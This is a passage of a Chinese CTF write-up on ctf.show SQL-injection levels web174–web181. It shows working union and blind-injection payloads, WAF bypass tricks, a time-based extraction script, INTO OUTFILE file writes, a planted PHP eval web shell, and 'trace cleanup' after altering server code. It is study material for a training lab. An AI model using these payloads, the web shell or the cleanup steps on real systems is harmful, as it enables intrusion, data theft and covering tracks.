to_base64 → Y3Rmc2hvd3swMTg5OGY2Zi0xYWM4LTRjZGItODNjMC03NDk2ODM3MjExOTZ9
里面有数字吗？有（2、3、4、0、9、8、6、5……）→ 直接回显必被拦
```

所以再加一层 replace，把每个数字换成 `^A`~`^J`（`^` 是前缀记号，A~J 对应 0~9）：

```sql
-1' union select 'a',replace(to_base64(password),'0','^A')--+
```

```
-1' union select 'a',replace(replace(replace(replace(replace(replace(replace(replace(replace(replace(to_base64(password),'0','^A'),'1','^B'),'2','^C'),'3','^D'),'4','^E'),'5','^F'),'6','^G'),'7','^H'),'8','^I'),'9','^J') from ctfshow_user4 where username='flag'--+
```

![image-20261128193205127](/assets/ctfshow-web-sqli/image-20261128193205127.png)

十层 replace 套在 to_base64 外面：

```json
{"username":"a","password":"Y^DRmc^Chvd^DswMTg^FOGY^CZi^AxYWM^ELTRjZGItODNjMC^A^DNDk^CODM^DMjExOTZ^J"}
```

整个字符串里没有数字 → 放行。

本地逆运算两步：

1. `^A`→0、`^B`→1……`^J`→9，还原出 base64 原文：`Y3Rmc2hvd3swMTg5OGY2Zi0xYWM4LTRjZGItODNjMC03NDk2ODM3MjExOTZ9`
2. base64 解码 → 得到 flag

![image-20261128193329824](/assets/ctfshow-web-sqli/image-20261128193329824.png)

##### Q1：为什么要带 `^` 前缀？

base64 的字母表里本来就有大写字母 A~J，如果直接把 `0` 换成 `A`，替换后的 A 分不清哪些是标记、哪些是原文。`^` 不在 base64 字母表里，标记和原文不会混（用 `_a_` 下划线也是同一个道理）。

##### Q2：标记和原文：

base64 的字母表是 `A-Z a-z 0-9 + /`，也就是说**编码结果里本来就可能有大写字母**。替换完成后，字符串里的大写字母就有了两种来源：

- **原文**：base64 编码自己产生的，比如结果开头的 `Y`——还原时保持原样
- **标记**：我们把数字换出来的字母，比如 `^D` 代表数字 3——还原时换回数字

拿实测结果 `Y^DRmc^Chvd^Ds...` 看：开头的 `Y` 是原文，`^D`、`^C`、`^A` 是标记（分别代表 3、2、0），还原时只动带 `^` 的。

假如不加前缀、直接把 `0` 换成 `A`：结果里的 `A` 就分不清是“编码自然产生的”还是“代表数字 0 的标记”。还原时把所有 A 换回 0，会把原文那些无辜的 A 也改坏，数据直接损坏。`^` 不在 base64 字母表里，见到 `^X` 就 100% 是标记，原文就不会被误伤。

#### 法4：into outfile，把结果写到靶机上

MySQL 账号有 FILE 权限（靶机默认放开了）时，可以让查询结果直接落盘：

```sql
1' union select username,password from ctfshow_user4 into outfile '/var/www/html/flag.txt'--+
```

查询结果写进了文件、不会进入 PHP 的检查逻辑，所以数字和 flag 原样保存。直接访问 `http://靶场地址/flag.txt` 就能看到全表。

##### Q1：为什么使用这个路径`/var/www/html/` ？

它是 Linux 下 Apache 最常见的默认网站根目录（Debian/Ubuntu 系 Apache 装完就是这个路径），ctf.show 靶机用的就是默认配置。之所以写在这里，是因为写进去的内容要能通过浏览器访问：`http://靶场/flag.txt` 对应的就是磁盘上的 `/var/www/html/flag.txt`。要是写到 `/tmp/flag.txt`，文件也在，但浏览器永远访问不到。

如果不是在这个路径呢？那就验证呗。

验证方法：写完访问一下就知道。猜错了（写入失败或访问 404）就按常见顺序换：`/usr/share/nginx/html/`（Nginx 常见默认）→ `/var/www/`（老版本写法）。

另外还有两个前提条件，靶机也都放开了：MySQL 账号要有 **FILE 权限**；`secure_file_priv` 配置为空（不限制写入目录）。真实环境里这两项通常被收紧，所以 outfile 在实战中经常用不了。

![image-20261128192853591](/assets/ctfshow-web-sqli/image-20261128192853591.png)

#### 法5：webshell：

##### 1.木马payload：

```sql
1' union select 1,"<?php @eval($_POST[1]);?>" into outfile '/var/www/html/shell.php'--+
```

![image-20261128215118771](/assets/ctfshow-web-sqli/image-20261128215118771.png)

##### 2.蚁剑右键「添加数据」：

URL 填 `http://目标/shell.php`，连接密码填 `1`（对应 `$_POST[1]`），编码 UTF-8，类型 PHP，其余默认。

![image-20261128215110720](/assets/ctfshow-web-sqli/image-20261128215110720.png)

##### 3.点「测试连接」

通了就保存，然后双击进入。

![image-20261128215137774](/assets/ctfshow-web-sqli/image-20261128215137774.png)

##### 4.进「文件管理」去改过滤文件。

页面加载的是 `js/v4.js`，它请求的是 `api/v4.php`，所以要改的是 `api/` 目录下的 `api/v4.php`（有的版本把过滤单独抽成 `api/v4-waf.php`，由 v4.php include 进来，那就改那个文件）。

打开后能看到真实的过滤——在 while 循环里逐行检查，命中的行不放进结果：

```php
while ($row = $result->fetch_object()){
    if(!preg_match('/flag|[0-9]/i', json_encode($row))){
        $ret['msg']='查询成功';
        array_push($ret['data'], $row);
    }
}
```

##### 5.改之前先备份：

把这份源码全选复制，存到本地一份（或在蚁剑里新建 `v4.php.bak` 粘贴进去）。

##### 6.修改过滤条件

选中整个 while 块，替换成（删掉 if 判断，让每行结果无条件放进返回）：

```
while ($row = $result->fetch_object()){
    $ret['msg']='查询成功';
    array_push($ret['data'], $row);
}
```

![image-20261128215621852](/assets/ctfshow-web-sqli/image-20261128215621852.png)

![image-20261128220039842](/assets/ctfshow-web-sqli/image-20261128220039842.png)

##### 7.保存后回到浏览器，注入点就能无过滤跑普通 payload：

```
-1' union select username,password from ctfshow_user4 where username='flag'--+
```

![image-20261128220022113](/assets/ctfshow-web-sqli/image-20261128220022113.png)

##### 8.做完题把源码改回原样（把备份内容粘回去保存）

这是安全渗透第七阶段里的“痕迹清理”：改了目标应用，要能够恢复，抹除痕迹。

### web175

进入到`select-no-waf-5.php`界面里

![image-20261129085356258](/assets/ctfshow-web-sqli/image-20261129085356258.png)

#### php代码逻辑

```
//检查结果是否有flag
    if(!preg_match('/[\x00-\x7f]/i', json_encode($ret))){
      $ret['msg']='查询成功';
    }
```

这次的检查器直接登顶了：`\x00-\x7f` 是**整个 ASCII 字符集**。也就是说返回的 JSON 里不能出现任何 ASCII 字符——可 JSON 的结构符号（`{}"":,`）本身就是 ASCII，所以**任何回显都不可能通过检查**。

查询语句还是 2 列，表名变成 `ctfshow_user5`（接口 `api/v5.php?id=`）：

```php
$sql = "select username,password from ctfshow_user5 where username !='flag' and id = '".$_GET['id']."' limit 1;";
```

#### 探测：回显都没了

```
id=1                          -> {"code":0,"msg":"查询失败","count":1,"data":[]}
1' and 1=1--+                 -> {"code":0,"msg":"查询失败","count":1,"data":[]}
1' and 1=2--+                 -> {"code":0,"msg":"查询失败","count":1,"data":[]}
-1' union select 'a','b'--+   -> 还是“查询失败”，data 空
```

![image-20261129090824501](/assets/ctfshow-web-sqli/image-20261129090824501.png)

![image-20261129090838589](/assets/ctfshow-web-sqli/image-20261129090838589.png)

不管输入什么，永远是一模一样的“查询失败 + 空数据”——布尔盲注的真假信号也没了。所以web171~174 的“可逆变换”路线用不了了：hex、base64、replace 的**输出仍然是 ASCII 字符**，但是不管怎么编码都绕过不了 `\x00-\x7f` 这个ASCII 字符集。

剩下的路只有两条：**绕过检查器的通道**（outfile 落盘、写 shell），和**时序侧信道**（时间盲注）。

#### 法1：into outfile，一次请求拿 flag

结果直接写进文件，根本不经过 PHP 的检查逻辑（路径分析见 web174）：

```sql
1' union select username,password from ctfshow_user5 into outfile '/var/www/html/flag.txt'--+
```

![image-20261129090902974](/assets/ctfshow-web-sqli/image-20261129090902974.png)

接口返回空响应是正常的（结果进了文件），然后直接访问：

```
http://靶场地址/flag.txt
```

![image-20261129090922039](/assets/ctfshow-web-sqli/image-20261129090922039.png)

#### 法2：时间盲注，用时间当信号

outfile 走不通的时候（比如 FILE 权限被收了），还有时间盲注。回显虽然没有了，但 `sleep()` 还能执行——**响应时间就是新的信号通道**：

```sql
1' and if(1=1,sleep(5),0)--+   → 耗时 5.4s（真）
1' and if(1=2,sleep(5),0)--+   → 耗时 0.4s（假）
```

把 `1=1` 换成对 flag 每个字符的判断（结构同 web174 的布尔盲注，只是把“看回显”换成“看耗时”）：

```sql
1' and if(ascii(substr((select password from ctfshow_user5 where username='flag'),1,1))>100,sleep(1.5),0)--+
```

这里用了个**timeout 技巧**加速：脚本里把 requests 的超时设成 0.7 秒，而 `sleep(1.5)` 要睡 1.5 秒——

- 条件为真 → 服务器睡 1.5 秒 → 请求**超时** → 真
- 条件为假 → 服务器立刻返回 → 0.4 秒内收到 → 假

每问只花 0.7 秒左右，二分 7 次锁定一个字符。

完整脚本：

```python
import requests
import urllib3
urllib3.disable_warnings()

url = 'http://【靶场地址】/api/v5.php'
flag = ''

for i in range(1, 60):
    low, high = 32, 126
    while low < high:
        mid = (low + high) // 2
        payload = (f"?id=1' and if(ascii(substr((select password from ctfshow_user5 "
                   f"where username='flag'),{i},1))>{mid},sleep(1.5),0)--+")
        try:
            requests.get(url + payload, timeout=0.7, verify=False)
            high = mid          # 没超时 = 条件为假
        except requests.exceptions.Timeout:
            low = mid + 1       # 超时 = sleep 触发 = 条件为真
    if low <= 32 or low >= 127:
        break                   # 取不到字符了，结束
    flag += chr(low)
    print(flag)
    if '}' in flag:
        break                   # 拿到完整 flag 就停
```

### web176

页面是 `select-waf.php`。从名字能看出，这一题的过滤挪到了**输入侧**——171~175 都是过滤输出（前面“payload作用层”里的③④），而①输入侧检查出现在这里了。

![image-20261129091339641](/assets/ctfshow-web-sqli/image-20261129091339641.png)

#### 探测：先摸清 WAF 管什么

```
id=1                          -> admin，正常
1' and 1=1%23                 -> admin，正常
' or 1=1%23                   -> 全表 22 行，万能密码直接过了
-1' union select 1,2%23       -> 空响应
```

能注入、输出也不拦（连数字都正常回显），卡住的是 union select。变换大小写逐个试全部失败——这个 WAF 是**不分大小写、命中即终止**的类型（类似 `preg_match('/select/i')` 命中直接 die），大小写绕不过，双写也绕不过。

#### Q1：`and 1=1%23` 和 `or 1=1%23` 在做什么？

这两个是黑盒测试的标准开场动作，分工不同：一个是**试纸**（确认注入），一个是**撬棍**（捞数据）。

```sql
select id,username,password from ctfshow_user
where username != 'flag' and id = '【输入】' limit 1;
```

**试纸：`1' and 1=1%23` / `1' and 1=2%23`**

拼完是：

```sql
... where username != 'flag' and id = '1' and 1=1#' limit 1;
```

`%23` 解码成 `#`，注释掉后面的 `' limit 1;`，实际执行 `... id = '1' and 1=1`，三条条件全真 → 返回 admin。

![image-20261129095947700](/assets/ctfshow-web-sqli/image-20261129095947700.png)

它的用法永远成对出现：

```sql
1' and 1=1%23   -> 返回 admin（真）
1' and 1=2%23   -> 返回空（假）
```

![image-20261129100005541](/assets/ctfshow-web-sqli/image-20261129100005541.png)

两条**响应不同**，说明 `1=1` / `1=2` 进入到了 SQL 被执行 → 注入确认；两条**相同**，输入只是普通字符串 → 没注入。它不取数据，只回答“我的输入有没有变成 SQL 代码”，所以叫试纸——一真一假对照。在 web176 里它还顺带证明了：单引号`'`、and、`%23` 都没被 WAF 过滤（黑盒摸 WAF 边界，就用这种简单的语句逐个部件尝试）。

**撬棍：`' or 1=1%23`（万能密码）**

注意输入开头就是引号，拼完是：

```sql
... where username != 'flag' and id = '' or 1=1#' limit 1;
```

注释掉尾巴后，按 and/or 优先级分组：

```sql
(username != 'flag' and id = '') or (1=1)
```

前半段 `id=''` 表里不存在 → 假；后半段 `1=1` 恒真。“假 or 真” = 真 → **所有行都满足条件**，整张表被捞出来。`limit 1` 只显示第一行 admin，把 limit 调大就看到全部 22 行——包括被 `username != 'flag'` 藏起来的 flag 行。

![image-20261129100208769](/assets/ctfshow-web-sqli/image-20261129100208769.png)

“万能密码”的典故就是这么来的：老系统登录 SQL 是 `where user='输入' and pass='输入'`，输入 `' or 1=1-- ` 让条件恒真，不知道密码也能登录。

| | `1' and 1=1%23` / `1' and 1=2%23` | `' or 1=1%23` |
|---|---|---|
| 目的 | **确认**注入存在 | **取出**数据 |
| 输入开头 | `1'`（先带正常值再闭合） | `'`（直接闭合，让原条件死掉） |
| 关键词 | and + 恒真/恒假 对照 | or + 恒真 |
| 返回 | admin 或空（真假信号） | 全表数据 |

这些payload在以后每道题开头都会用到：**试纸确认“能不能注入”，撬棍确认“能捞什么东西出来”，再根据被过滤的关键词换payload**。

### web177

![image-20261129102719378](/assets/ctfshow-web-sqli/image-20261129102719378.png)

#### 探测：先摸清 WAF 

```
1' and 1=1%23              -> 空响应      ← 以前一直好使的语句突然不行了
1'/**/and/**/1=1%23        -> admin 正常  ← 把空格换成 /**/ 就过了
1'/**/and/**/1=2%23        -> 查询失败（假信号正常）
-1'/**/or/**/1=1%23        -> 正常        ← 减号没被拦
```

![image-20261129104705313](/assets/ctfshow-web-sqli/image-20261129104705313.png)

![image-20261129104720400](/assets/ctfshow-web-sqli/image-20261129104720400.png)

![image-20261129104735656](/assets/ctfshow-web-sqli/image-20261129104735656.png)

![image-20261129104755080](/assets/ctfshow-web-sqli/image-20261129104755080.png)

结论：**空格被过滤**，`/**/` 能替代空格。

这里有个连带影响要注意：`--+` 不能再用了——`+` 解码后就是空格，空格被过滤，`-- ` 就不再是合法注释。注释符改用 `%23`。

#### 法1：使用`/**/`代替空格

空格用 `/**/` 顶上，拿 flag：

```sql
1'/**/or/**/username='flag'%23
```

![image-20261129104829953](/assets/ctfshow-web-sqli/image-20261129104829953.png)

#### 法2：union 变体：

```sql
-1'/**/union/**/select/**/1,2,group_concat(username,password)/**/from/**/ctfshow_user/**/where/**/username='flag'%23
```

![image-20261129104907097](/assets/ctfshow-web-sqli/image-20261129104907097.png)

- **空格是 SQL 里最常见的隐形分隔符**，被过滤后用 `/**/`（内联注释，MySQL 把它当分隔符）顶上是标准姿势，`%0b`（垂直制表符）等也可以
- **过滤有连带效应**：过滤了空格，所有“靠空格工作”的写法都要连带换掉——`--+` 失效改 `%23`，`limit` 前后的空格全要换 `/**/`

### web178

web177 的 `/**/` 绕过在这里失效了——WAF 又升级，把 `/**/` 和空格一起拦了。

![image-20261129105512651](/assets/ctfshow-web-sqli/image-20261129105512651.png)

#### 探测：`/**/` 也被拦了

```
1'/**/and/**/1=1%23      -> 空响应    ← 177 的绕过失效
1'%0aand%0a1=1%23        -> admin 正常
1'%09and%091=1%23        -> admin 正常
1'%0band%0b1=1%23        -> admin 正常
1'%0dand%0d1=1%23        -> admin 正常
```

空格和 `/**/` 都在黑名单里，但 MySQL 还有一整族合法空白符可以用——`%09`(Tab)、`%0a`(换行)、`%0b`、`%0d`(回车)。

#### 法1：使用`%09`、`%0a`、`%0b`、`%0d`、`%0c`代替空格

```sql
1'%0aor%0ausername='flag'%23
```

![image-20261129123649587](/assets/ctfshow-web-sqli/image-20261129123649587.png)

#### 法2：union 变体

```sql
-1'%0aunion%0aselect%0a1,2,group_concat(username,password)%0afrom%0actfshow_user%0awhere%0ausername='flag'%23
```

万能密码 `'or'1'='1'%23` 配合 limit 调大，能看到全表 22 行。

![image-20261129123711452](/assets/ctfshow-web-sqli/image-20261129123711452.png)

#### 法3：零空格写法

引号紧贴，不含空格：

```sql
'or'1'='1'%23        -- or'1'='1' 里没有任何空格
'||1=1%23            -- || 是逻辑或，同样零空格
```

空格类过滤对这种写法无效。

![image-20261129123738507](/assets/ctfshow-web-sqli/image-20261129123738507.png)

![image-20261129123807105](/assets/ctfshow-web-sqli/image-20261129123807105.png)

#### 法4：like 代替 =，比较符两侧也不用空格

`like` 两侧天然不需要空格，可以拿来顶替 `=` 做"零空格比较"。但有个问题需要注意：直接把列名和 like 用引号粘住（`'or'username'like'flag'`）会把 `username` 变成==字符串常量==而不是列名——要用括号把列名框回"列"的身份：

```sql
1'or(username)like'flag'%23
```

![image-20261129200545457](/assets/ctfshow-web-sqli/image-20261129200545457.png)

###### Q1：为什么使用引号，列名就变字符串了？

把注入拼完后的 WHERE 长这样（查询模板同前，输入是 `'or'username'like'flag'%23`）：

```sql
... and id = ''or'username'like'flag'#' limit 1;
```

SQL 解析器**不管你的意图，只逐字符扫描**，遇到 `'` 就切换"字符串内/外"状态。这串里的 6 个引号两两配对：

```sql
and id = '' or 'username' like 'flag' #' limit 1;
       └┬┘    └───┬───┘       └┬─┘
     字符串1   字符串2       字符串3
      (空)   "username"     "flag"
```

- `id = ''` → 空字符串（模板自带的开引号 + 输入的第一个引号，一开一关正好配对）
- `or` → 关键字
- `'username'` → **字符串常量 "username"**——`or` 后面解析器期待一个值，看到 `'` 就进字符串，读到下一个 `'` 才出来，想当列名用的 `username` 被整段圈了进去
- `like` → 操作符
- `'flag'` → 字符串常量

所以真正执行的是：`id = '' OR 'username' LIKE 'flag'`。

`'username' LIKE 'flag'` 是**两个常量在比较**：左边是写死的字符串 "username"，右边是模式 "flag"，"username" 匹配不上 "flag" → 假。

注意 LIKE 本身匹配的对象是**字符串**，不是行也不是列；行和列的区别来自**表达式里有没有列引用**。WHERE 是逐行求值的：

| 行 | 该行 username 的值 | `username LIKE 'flag'`（左边是列） | `'username' LIKE 'flag'`（左右全是常量） |
|---|---|---|---|
| admin 那行 | admin | 假 | 假 |
| flag 那行 | flag | **真** ← 代入的是该行的列值 | 假 ← 与行完全无关 |

- 左边是**列名**：每一行代入**该行的 username 值**，flag 那行代入 "flag"，匹配成功 → 这一行被筛出来
- 左边是**常量**：代入的是写死的字符，**任何行的数据都不参与**，每行算出来一模一样

所以这个表达式**不需要读表里的任何数据**——就算把表清空，结果还是假。没有任何行能让 WHERE 为真 → 0 行返回。

顺带一提，常量比较不一定恒假：`'username' LIKE '%e%'` 就是真（"username" 里有 e）——要是这么写，WHERE 变成"假 OR 真"，全表反而都会被吐出来。本题恒假只是因为 "flag" 这个无通配符模式恰好匹配不上 "username"。

列名和常量的身份差别：

| 写法 | 解析器怎么理解 |
|---|---|
| `username`（裸词） | 先按列名去找，找不到才报错 |
| `'username'`（单引号） | **无条件是字符串**，8 个字符的常量 |
| `` `username` ``（反引号） | 无条件是标识符（列名） |

想让 `username` 保持"列"的身份又不出现空格，有三种方法：

1.**括号框住**：`(username)like'flag'`——括号强制里面是表达式，裸词恢复列名身份，就是上面法4 用的写法

2.**反引号框住**：`` 1'or`username`like'flag'%23 ``——反引号是 MySQL 的"标识符专用引号"，URL 里写成 `%60username%60`；括号被拦的题（比如 web179）可以试这条

3.**空白符隔开**：`username%0clike%0c'flag'`——只要两边站着合法分隔符而不是引号，裸词就还是列名。

### web179

![image-20261129185616846](/assets/ctfshow-web-sqli/image-20261129185616846.png)

web178 的空白符族（`%09`、`%0a`、`%0b`）大部分被拦，**括号 `( )` 也进了黑名单**——整族空白符里只剩 **`%0c`（form feed，换页符）**。

#### 探测：空白符族都用不了，括号也没了

```
1'%09and%091=1%23      -> 空响应      ← %09 被拦
1'%0aand%0a1=1%23      -> 空响应      ← %0a 被拦
1'%0band%0b1=1%23      -> 空响应      ← %0b 被拦
1'%0cand%0c1=1%23      -> admin 正常  ← %0c 能用
1'%09or%09(1=1)%23     -> 空响应      ← 括号也被拦
'or'1'='1'%23          -> admin 正常  ← 零空格零括号写法不受影响
'||1=1%23              -> admin 正常
```

#### 法1：%0c 替空格 + union

```sql
-1'%0cunion%0cselect%0c1,2,password%0cfrom%0cctfshow_user%0cwhere%0cusername='flag'%23
```

![image-20261129192702269](/assets/ctfshow-web-sqli/image-20261129192702269.png)

#### 法2：like 代替 =（零括号）

括号被拦后，含括号的写法都不能用，可以用 like 模糊匹配替代 `=`：

```sql
-1'%0cor%0cusername%0clike%0c'%25f%25'%23
```

![image-20261129195032347](/assets/ctfshow-web-sqli/image-20261129195032347.png)

注意通配符 `%` 要写成 `%25`：URL 解码时使用 `%f%23` 会出现问题——`%f%` 是无效的编码序列，被原样保留成字面 `%f`，`%23` 则解码成 `#`，最终 LIKE 的模式变成了 `%f#`（匹配“以 f# 结尾”的行，表里没有），而且 `#` 被吞进了字符串里，尾部 `' limit 1;` 没被注释掉，整条 SQL 就是查不到东西。写成 `%25` 后，服务器收到的才是 `like '%f%'#`——模式正确、注释正确。

`%f%` 匹配 username 里含 f 的行——表里只有 flag 用户的名字含 f，所以能够命中。

把正确版逐层拆开看（`<FF>` 是 `%0c` 解码出的换页符，`<井>` 是 `%23` 解码出的 `#`）：

```
第0层 浏览器输入框 :
  -1'%0cor%0cusername%0clike%0c'%25f%25'%23

第1层 URL 里实际发送（JS 原样拼接，不做转换）:
  api/?id=-1'%0cor%0cusername%0clike%0c'%25f%25'%23&page=1&limit=10

第2层 PHP 解码后收到的 $_GET['id']:
  -1'<FF>or<FF>username<FF>like<FF>'%f%'<井>

第3层 拼成的完整 SQL:
  select ... where username != 'flag' and id = '-1'<FF>or<FF>username<FF>like<FF>'%f%'<井>' limit 1;

第4层 MySQL 解析:
  - '%f%' 字符串里的 % 是通配符
  - <井> 开始是注释 → ' limit 1; 被忽略
  - 等效执行: ... like '%f%' → 匹配 flag 行
```

如果使用 `'%f%23` ：

```
第0层: -1'%0cor%0cusername%0clike%0c'%f%23
第2层 PHP 收到: -1'<FF>or<FF>username<FF>like<FF>'%f<井>
第3层 完整 SQL: ... like '<FF>%f<井>' limit 1;
第4层 MySQL: LIKE 模式是 %f#（匹配“以 f# 结尾”的行）→ 表里没有 → 0 行匹配
```

规则按层来记：

| 层 | 它认识的“特殊字符” | 想让它看到什么，就在上一层怎么写 |
|---|---|---|
| 第1层 URL 解码 | `%XX` 是转义序列 | 给 PHP 一个 `%` → 写 `%25`；给 `#` → 写 `%23` |
| 第2层 PHP | 拿到的就是普通字符串 | 直接拼进 SQL |
| 第4层 MySQL | `#` 是注释、`%` 在 LIKE 里是通配符、`'` 是字符串边界 | 由前两层送什么决定 |

**`%25` 和 `%23` 都是给第 1 层解码器的指令，分别换来第 2 层的 `%` 和 `#`——然后才轮到 MySQL 解释这两个字符在自己的世界里是什么意思。**

#### 法3：使用零空格写法

```
'or'1'='1'%23
```

![image-20261129193740929](/assets/ctfshow-web-sqli/image-20261129193740929.png)

```
'||1=1%23
```

![img](/assets/ctfshow-web-sqli/f18d5c8e-afde-45bd-a11d-75c571a9de18.png)

### web180

![image-20261130201423613](/assets/ctfshow-web-sqli/image-20261130201423613.png)

注释符被封了。前面几题一直用 `%23`（`#`）收尾， `#` 在这里进了黑名单。

#### 探测：`%23` 失效，`--%0c` 接管

```
1'%0cand%0c1=1%23      -> 空响应        ← # 被拦
1'%0cand%0c1=1--%0c    -> admin 正常    ← -- 后面跟换页符，合法注释
1'%0cand%0c1=2--%0c    -> 查询失败（假信号正常）
'or'1'='1'%23          -> 空响应
'or'1'='1'--%0c        -> 全表 22 行
```

`--%0c` 为什么能当注释：MySQL 要求 `--` 后面跟一个空白符才算注释，而换页符 `%0c` 正好在 MySQL 的空白符名单里（空格、Tab、换行、回车、换页）。

#### `--` 后面跟什么要测一下才知道

把各种控制字符都试一遍：

| `--` 后的字符 | 结果 |
|---|---|
| `%09` `%0a` `%0b` `%0d` | 被 WAF 拦 |
| `%0c` | 可用 |
| `%0e` `%0f` `%10` `%11` `%12` | 可用 |

```
1'%0eand%0e1=1--%0e   -> 空响应    ← %0e 当分隔符不行
1'%0cand%0c1=1--%0c   -> admin 正常 ← %0c 两用
```

- **`%0c` 是能够两用**：既能当 token 分隔符（`select%0c1,2`），又能当 `--` 后的注释终止符
- **`%0e`~`%12` 只能当注释终止符**：MySQL 词法里真正的空白符只有空格、Tab、换行、回车、换页；`%0e` 以上只是“`--` 注释判定能接受的非字母数字字符”，分隔 token 不行

##### Q1：什么叫 token 分隔符？

MySQL 拿到 SQL 字符串后，第一步是**切成一个个词**（词法单元，token）：关键字、标识符、数字、逗号、字符串……切开之后才交给语法分析。

```sql
select 1     →  [select] [1]      两个 token：关键字 + 数字
select1      →  [select1]         一个 token：标识符（列名）
```

中间那个空格没了，两个词就粘成一个。所以分隔符的作用是告诉词法分析器“这个词到这里结束”。

MySQL 8.0：

```
select\x0c1   →  1                       0x0C 是空白，正常切开
select\x0e1   →  ERROR 1064 near '1'     0x0E 不是空白，粘成一个标识符，语法崩
```

MySQL 认作空白的只有这 6 个字符：

| 字符 | 十六进制 | URL 写法 |
|---|---|---|
| 空格 | 0x20 | `%20` 或 `+` |
| Tab | 0x09 | `%09` |
| 换行 | 0x0A | `%0a` |
| 垂直制表 | 0x0B | `%0b` |
| 换页 | 0x0C | `%0c` |
| 回车 | 0x0D | `%0d` |

##### Q2：“`--` 注释判定能接受的非字母数字字符”是什么意思？

MySQL 手册对 `--` 注释的规定是：`--` 后面必须跟**至少一个空白符或控制字符**。注意是“或”——判据比空白宽得多：**任何控制字符**（0x00–0x1F 以及 0x7F）都算。

```
select 1--\x0c   →  1    
select 1--\x0e   →  1    
select 1--\x10   →  1    
select 1--\x7f   →  1    （DEL 也算控制字符）
```

所以那句话的意思是：读到 `--` 时，只要下一个字节是控制字符（哪怕它不是空白），MySQL 就认为注释开始了。它只用来**判断注释从哪开始**，不负责“把两个词隔开”。

| 字符 | 能当 token 分隔符吗 | 能终止 `--` 注释吗 |
|---|---|---|
| `0x0C` 换页 | 能 | 能 |
| `0x0E` | 不能 | 能 |
| `0x10` | 不能 | 能 |
| `0x7F` DEL | 不能 | 能 |

**`%0c` 同时满足两套规则，`%0e` 以上只满足注释那个宽松规则。**

##### Q3：这对 payload 有什么实际影响？

web180 里每个空格位置都要用 `%0c`，同一个字符要同时干两件事：

```sql
1'%0cunion%0cselect%0c1,2,password%0cfrom%0c...--%0c
   ↑            ↑                    ↑          ↑
  分隔          分隔                 分隔       终止注释
```

如果把某个位置换成 `%0e`：

```sql
1'%0eunion%0e...
```

第一个位置是“分隔 token”，`0x0E` 不合格 → 粘词 → 1064 → 空响应。

#### 法1：万能密码

```
'or'1'='1'--%0c
```

![image-20261130201305284](/assets/ctfshow-web-sqli/image-20261130201305284.png)

拼接后是

```
$sql = "select id,username,password from ctfshow_user where username !='flag' and id = ''or'1'='1'--%0c' limit 1;";
```

`$sql = "select id,username,password from ctfshow_user where username !='flag' and id = ''`因为`id=''`为空，与`$sql = "select id,username,password from ctfshow_user where username !='flag'`and连接所以这串代码`$sql = "select id,username,password from ctfshow_user where username !='flag' and id = ''`为假，or后面的`'1'='1'`为真，所以整个句子的逻辑为真，返回所有行。`--%0c`已经把后面的内容注释掉了，所以对前面代码的句子没有影响。

#### 法2：union + `%0c`

```sql
1'%0cunion%0cselect%0c1,2,password%0cfrom%0cctfshow_user%0cwhere%0cusername='flag'--%0c
```

![image-20261130202125945](/assets/ctfshow-web-sqli/image-20261130202125945.png)

#### 法3：like（零括号）

```sql
-1'%0cor%0cusername%0clike%0c'%25f%25'--%0c
```

![image-20261130202137846](/assets/ctfshow-web-sqli/image-20261130202137846.png)

`%` 通配符仍要写 `%25`，收尾换 `--%0c`。

### web181

![image-20261130203450736](/assets/ctfshow-web-sqli/image-20261130203450736.png)

先拿 web180 的套路探测：

```
1'%0cor%0c1=1--%0c
```

能看到所有行，flag 就在里面——说明 `%0c` 在这一题依然可用。

![image-20261130203549374](/assets/ctfshow-web-sqli/image-20261130203549374.png)

#### 页面贴的 waf 是假的

页面写的过滤函数是：

```php
function waf($str){
  return preg_match('/ |\*|\x09|\x0a|\x0b|\x0c|\x00|\x0d|\xa0|\x23|\#|file|into|select/i', $str);
}
```

把 `\x0c` 写进了黑名单，但探测的时候发现`%0c` **能用**。

#### 法1：借模板尾部的引号，注释不用写了

```sql
-1'%0cor%0cusername%0clike%0c'flag
```

拼出来是：

```sql
select ... where username != 'flag' and id = '-1'<FF>or<FF>username<FF>like<FF>'flag' limit 1;
```

![image-20261130204659682](/assets/ctfshow-web-sqli/image-20261130204659682.png)

#### 法2：零空格零注释

```sql
-1'||username='flag
```

`||` 是逻辑或，两边紧贴引号，没有用空格也没有用注释符。

![image-20261130204903507](/assets/ctfshow-web-sqli/image-20261130204903507.png)

##### Q1：这条 payload 是怎么拼进去的？

模板还是：

```sql
select id,username,password from ctfshow_user
where username != 'flag' and id = '【输入】' limit 1;
```

输入 `-1'||username='flag` 后：

```sql
select id,username,password from ctfshow_user
where username != 'flag' and id = '-1' || username = 'flag' limit 1;
                                  └┬─┘    └──────┬──────┘ └──┬──┘
                            我们的 -1'     我们的 ||username=   'flag 没闭合
                                 ↑                              ↑
                          模板开引号+我们的 '          模板自带的尾部 ' 帮忙闭合
```

##### Q2：逻辑是怎么算的？

`||` 在 MySQL 默认模式（`sql_mode` 不含 `PIPES_AS_CONCAT`）里就是**逻辑或**，等价 `or`。比较符 `=` 优先级高于 `||`，`AND` 又高于 `OR`，所以整句解析成：

```sql
(username != 'flag' AND id = '-1')  OR  (username = 'flag')
```

所以只有 flag 那行返回，`limit 1` 正好保留它。

```sql
SELECT username FROM (SELECT 1 id,'admin' username UNION ALL SELECT 26,'flag') t
WHERE username != 'flag' AND id = '-1' || username = 'flag';
```

```
+----------+
| username |
+----------+
| flag     |
+----------+
```

##### Q3：为什么不用 `or` 而用 `||`？

- `or username` 中间**必须有空白**，而这题正常的空格被封；`||username` 紧贴也合法，正好躲过空格过滤
- `||` 是运算符符号，**自带 token 边界**，一个字符同时解决“分隔”和“逻辑或”两件事

##### Q4：`||` 有个前提——sql_mode

只有默认模式下 `||` 才是“或”。如果 MySQL 开了 `PIPES_AS_CONCAT`，它会变成**字符串拼接**

```sql
SET SESSION sql_mode='PIPES_AS_CONCAT';
SELECT '-1' || 'abc';        -- 结果 '-1abc'
```

同样那条 WHERE 在 `PIPES_AS_CONCAT` 下返回的是 **admin** 而不是 flag——整句被解析成了完全不同的比较链。所以这条 payload 能命中 flag，说明靶场用的是默认 sql_mode；真实环境若开了这个模式，就得改回 `or` 写法。

#### 法3：反引号也行

（把 `username` 钉回“列”的身份，见 web178 的 Q1）：

```sql
9999'or`username`='flag
```

![image-20261130210411941](/assets/ctfshow-web-sqli/image-20261130210411941.png)

##### Q1：反引号版是怎么拼、怎么算的？

拼进模板后：

```sql
select id,username,password from ctfshow_user
where username != 'flag' and id = '9999'or`username`='flag' limit 1;
                                  └──┬──┘└┬┘└────┬────┘└──┬──┘
